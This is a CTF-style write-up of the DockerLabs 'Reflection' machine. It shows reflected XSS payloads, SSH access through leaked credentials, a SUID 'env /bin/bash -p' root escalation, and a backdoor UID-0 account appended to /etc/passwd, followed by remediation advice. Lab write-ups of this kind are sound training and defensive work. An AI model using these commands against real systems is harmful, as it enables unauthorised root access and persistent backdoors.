machine: Reflection
author: dani-kl
date: 2026-12-02
platform: DockerLabs
category: Web / Linux Privilege Escalation
tags: [xss, reflected-xss, ssh, suid, env, gtfobins, linux, dockerlabs]
---

# 🪞 Reflection — DockerLabs Writeup

![Author](https://img.shields.io/badge/Author-dani--kl-blue?style=for-the-badge)
![Platform](https://img.shields.io/badge/Platform-DockerLabs-orange?style=for-the-badge)
![Result](https://img.shields.io/badge/Result-Rooted-success?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Web%20%2F%20Linux-red?style=for-the-badge)

**Author:** `dani-kl`  
**Machine:** `Reflection`  
**Date:** `2026-12-02`  
**Environment:** DockerLabs / Authorized lab environment  
**Target IP:** `<TARGET_IP>`

---

> ⚠️ **Disclaimer**  
> This writeup documents an authorized penetration testing / CTF-style exercise performed against a DockerLabs virtual machine.  
> The techniques described here must only be used on systems you own or have explicit permission to test.

---

## 🎯 Objective

The objective of this machine is to obtain full root access by chaining:

1. Web application enumeration.
2. Cross-Site Scripting validation through multiple forms.
3. Credential disclosure after completing the web challenge.
4. SSH initial access.
5. Local privilege escalation via a SUID binary.
6. Root-level account creation through `/etc/passwd` manipulation.

---

## 🧠 Attack Path Summary

```text
Machine Deployment
        ↓
Port Enumeration (nmap)
        ↓
Web Application Inspection (HTTP/80)
        ↓
XSS Payload Delivery through 4 forms
        ↓
Credential Disclosure via Orange Button
        ↓
SSH Login (TCP/22)
        ↓
Local Enumeration (SUID binaries)
        ↓
Abuse of SUID /usr/bin/env
        ↓
Privileged Bash Shell (euid=0)
        ↓
Root-equivalent user injected into /etc/passwd
        ↓
Full Root Access
```

---

## 📌 Machine Information

| Field | Value |
|---|---|
| Machine Name | Reflection |
| Platform | DockerLabs |
| Operating System | Linux |
| Open Ports | `22/tcp`, `80/tcp` |
| Initial Vector | Web XSS challenge leading to credential disclosure |
| Privilege Escalation | SUID abuse on `/usr/bin/env` |
| Final Result | `root` access |

---

## 1️⃣ Lab Deployment

The machine was deployed using the provided DockerLabs archive. After downloading and extracting the lab files, the deployment script was executed:

```bash
sudo bash auto_deploy.sh reflection.tar
```

Once the machine was running, the target IP was identified and used for the subsequent reconnaissance phase.

---

## 2️⃣ Reconnaissance and Port Enumeration

An Nmap scan was launched to enumerate exposed services and identify potential entry points.

```bash
nmap -p- --open -sS -sVC -T4 -n <TARGET_IP>
```

### Scan Interpretation

| Nmap Option | Purpose |
|---|---|
| `-p-` | Scan all 65535 TCP ports |
| `--open` | Show only open ports |
| `-sS` | TCP SYN scan |
| `-sVC` | Run default scripts and detect service versions |
| `-T4` | Faster timing template |
| `-n` | Disable DNS resolution |

### Discovered Services

Only two services were exposed:

```text
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

### Initial Analysis

- `SSH` on port `22` is likely the remote access service.
- `HTTP` on port `80` is the main attack surface.

At this stage, no direct SSH access is possible without valid credentials, so the web application becomes the primary target.

---

## 3️⃣ Web Application Enumeration

Browsing to the target IP revealed a web page containing four forms specifically designed for Cross-Site Scripting testing.

Each form was manually reviewed by inspecting the HTML source code and analyzing how user input was reflected or processed by the application.

---

## 4️⃣ Cross-Site Scripting Validation

The application required four different XSS-based validations. Each one tested a different payload context or encoding behavior.

---

### 🔹 Form 1 — Basic HTML Injection / XSS

The first form allowed HTML injection. The following payload was used to force JavaScript execution through an invalid image source:

```html
<img src=x onerror=alert(1)>
```

### Explanation

- `<img>` is an HTML tag used to load images.
- `src=x` points to an invalid resource.
- `onerror=alert(1)` executes JavaScript when the image fails to load.

This confirms that unsanitized user input is being reflected into the page.

---

### 🔹 Form 2 — Origin-Based JavaScript Execution

The second form was validated using a payload that displays the current domain:

```html
<img src=x onerror=alert(document.domain)>
```

### Explanation

Using `document.domain` demonstrates that the script executes inside the target web application's origin, which is more realistic for session theft, cookie access, or DOM manipulation attacks.

---

### 🔹 Form 3 — URL-Encoded Payload

The third form required URL encoding. The payload used was:

```text
<img%20src=x%20onerror=alert(1)>
```

### Explanation

- `%20` represents a space character.
- The application appears to expect or accept encoded input.
- This tests whether filtering can be bypassed using URL-encoded characters.

---

### 🔹 Form 4 — Query Parameter Injection

The fourth form reflected data from a URL parameter. The following payload was appended to the URL:

```text
?data=<script>alert(1)</script>
```

### Explanation

This demonstrates a classic reflected XSS scenario where user-controlled input from a query string is rendered without proper sanitization or output encoding.

---

## 5️⃣ Credential Disclosure

After successfully completing all four XSS validation forms, the web application displayed an orange button.

When this button was pressed, the application revealed SSH credentials.

This behavior simulates a common CTF-style logic flow:

```text
Complete web challenges → Unlock access credentials
```

From a red team perspective, this represents a severe design flaw: sensitive credentials should never be disclosed by client-side or web-based challenge completion.

---

## 6️⃣ Initial Access via SSH

Using the disclosed credentials, SSH access was obtained:

```bash
ssh <username>@<TARGET_IP>
```

Replace `<username>` with the username revealed by the web application.

Once authenticated, a low-privileged shell was obtained on the target host.

---

## 7️⃣ Post-Exploitation Enumeration

After gaining SSH access, local enumeration was performed to identify potential privilege escalation vectors.

Basic system information was collected:

```bash
id
hostname
uname -a
```

Then, SUID binaries were enumerated:

```bash
find / -type f -perm -4000 -exec ls -la {} \; 2>/dev/null
```

### Observed SUID Binaries

The following SUID binaries were found:

```bash
-rwsr-xr-- 1 root messagebus 51272 Sep 16  2023 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 653888 Jun 22  2024 /usr/lib/openssh/ssh-keysign
-rwsr-xr-x 1 root root 52880 Mar 23  2023 /usr/bin/chsh
-rwsr-xr-x 1 root root 35128 Oct 18  2024 /usr/bin/umount
-rwsr-xr-x 1 root root 72000 Oct 18  2024 /usr/bin/su
-rwsr-xr-x 1 root root 59704 Oct 18  2024 /usr/bin/mount
-rwsr-xr-x 1 root root 48896 Mar 23  2023 /usr/bin/newgrp
-rwsr-xr-x 1 root root 48536 Sep 20  2022 /usr/bin/env
-rwsr-xr-x 1 root root 88496 Mar 23  2023 /usr/bin/gpasswd
-rwsr-xr-x 1 root root 68248 Mar 23  2023 /usr/bin/passwd
-rwsr-xr-x 1 root root 62672 Mar 23  2023 /usr/bin/chfn
-rwsr-xr-x 1 root root 281624 Jun 27  2023 /usr/bin/sudo
```

### Key Finding

The most interesting binary was:

```bash
/usr/bin/env
```

This binary had the SUID bit set and was owned by `root`.

---

## 8️⃣ Privilege Escalation — SUID `env`

The `env` binary is commonly used to run commands under a modified environment. When `env` is owned by `root` and has the SUID bit set, it can be abused to execute a shell while preserving the effective UID.

The following command was used:

```bash
env /bin/bash -p
```

### Explanation

| Component | Purpose |
|---|---|
| `env` | Executes a command in a modified environment |
| `/bin/bash` | Launches Bash |
| `-p` | Prevents Bash from dropping effective privileges |

Because `env` has SUID root, the resulting shell inherits an effective UID of `root`.

### Verification

Inside the new shell:

```bash
id
```

Output:

```text
uid=1000(balu) gid=1000(balu) euid=0(root) groups=1000(balu),100(users)
```

### Interpretation

- `uid=1000(balu)` → real user remains `balu`
- `euid=0(root)` → effective UID is `root`
- This grants elevated access to protected resources, including `/etc/passwd`

---

## 9️⃣ Root Persistence via `/etc/passwd` Manipulation

With write access to `/etc/passwd`, a root-equivalent user can be injected manually.

This technique creates a new account with UID `0`, which is functionally equivalent to `root`.

---

### Step 1 — Generate a Password Hash

`openssl passwd` was used to generate a compatible password hash.

```bash
openssl passwd rooted
```

Example output:

```text
$1$aVMa1VFV$xcV8gEI9/sS/ObkpIzuaM/
```

> In a real engagement, a strong and unique password should be used. The password `rooted` is only shown here as a lab example.

---

### Step 2 — Append a Root-Equivalent User

The generated hash is inserted into `/etc/passwd` with UID `0` and GID `0`.

```bash
HASH="$(openssl passwd rooted)"
echo "admin:${HASH}:0:0:root:/root:/bin/bash" >> /etc/passwd
```

### Verification

Check the last line of `/etc/passwd`:

```bash
tail -1 /etc/passwd
```

Expected format:

```text
admin:$1$aVMa1VFV$xcV8gEI9/sS/ObkpIzuaM/:0:0:root:/root:/bin/bash
```

---

## 🔟 Escalation to Root via `su`

The newly created account was used to obtain a clean root session:

```bash
su - admin
```

Password:

```text
rooted
```

### Final Verification

```bash
id
whoami
hostname
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
root
2e6616ce3795
```

Full root access was achieved.

---

## 🚩 Capture Summary / CTF Evidence

| Stage | Evidence |
|---|---|
| Reconnaissance | Nmap showing ports `22` and `80` |
| Web Exploitation | XSS payloads executed in all four forms |
| Credential Leak | Orange button revealing SSH credentials |
| Initial Access | Successful SSH login |
| PrivEsc Enumeration | SUID list containing `/usr/bin/env` |
| Privilege Escalation | `env /bin/bash -p` producing `euid=0(root)` |
| Root Access | `uid=0(root)` shell obtained |




---

## 🧨 Security Findings and Business Impact

### 1. Cross-Site Scripting in Web Forms

**Risk:** High

The application reflected user-controlled input without proper sanitization or output encoding. This allowed JavaScript execution inside the victim's browser context.

**Impact:**

- Session hijacking
- Cookie theft
- Credential phishing
- Forced actions on behalf of users
- Client-side redirection

---

### 2. Credential Disclosure via Web Application Logic

**Risk:** Critical

The application disclosed SSH credentials after completing the XSS challenge.

**Impact:**

- Direct remote access
- Full compromise of user-level services
- Lateral movement potential

---

### 3. SUID Misconfiguration on `/usr/bin/env`

**Risk:** Critical

The `env` binary was owned by `root` and had the SUID bit enabled.

**Impact:**

- Local privilege escalation
- Root shell execution
- Full system compromise

---

### 4. Writable `/etc/passwd` from Privileged Context

**Risk:** Critical

Once the effective UID became root, modification of `/etc/passwd` allowed creation of a UID `0` account.

**Impact:**

- Persistent root access
- Backdoor account creation
- Full administrative compromise

---

## 🛡️ Remediation Recommendations

| Finding | Recommendation |
|---|---|
| XSS vulnerabilities | Apply context-aware output encoding, validate input, and implement a strong Content Security Policy |
| Credential disclosure | Never expose credentials through web application logic; use secure secret management |
| SSH password authentication | Enforce SSH key-based authentication and disable unused password logins where appropriate |
| SUID `/usr/bin/env` | Remove unnecessary SUID bit: `chmod u-s /usr/bin/env` |
| SUID abuse | Regularly audit SUID binaries and compare against known-good baselines |
| `/etc/passwd` tampering | Use file integrity monitoring and alert on changes to authentication files |
| Privilege escalation detection | Monitor execution of shells with `-p` flags and abnormal `su` activity |

---

## 📚 References

- OWASP Cross-Site Scripting:  
  https://owasp.org/www-community/attacks/xss/
- GTFOBins — `env`:  
  https://gtfobins.github.io/gtfobins/env/
- DockerLabs:  
  https://dockerlabs.es/

---

## 👤 Author

**Writeup by:** [dani-kl](https://github.com/dani-kl)

---

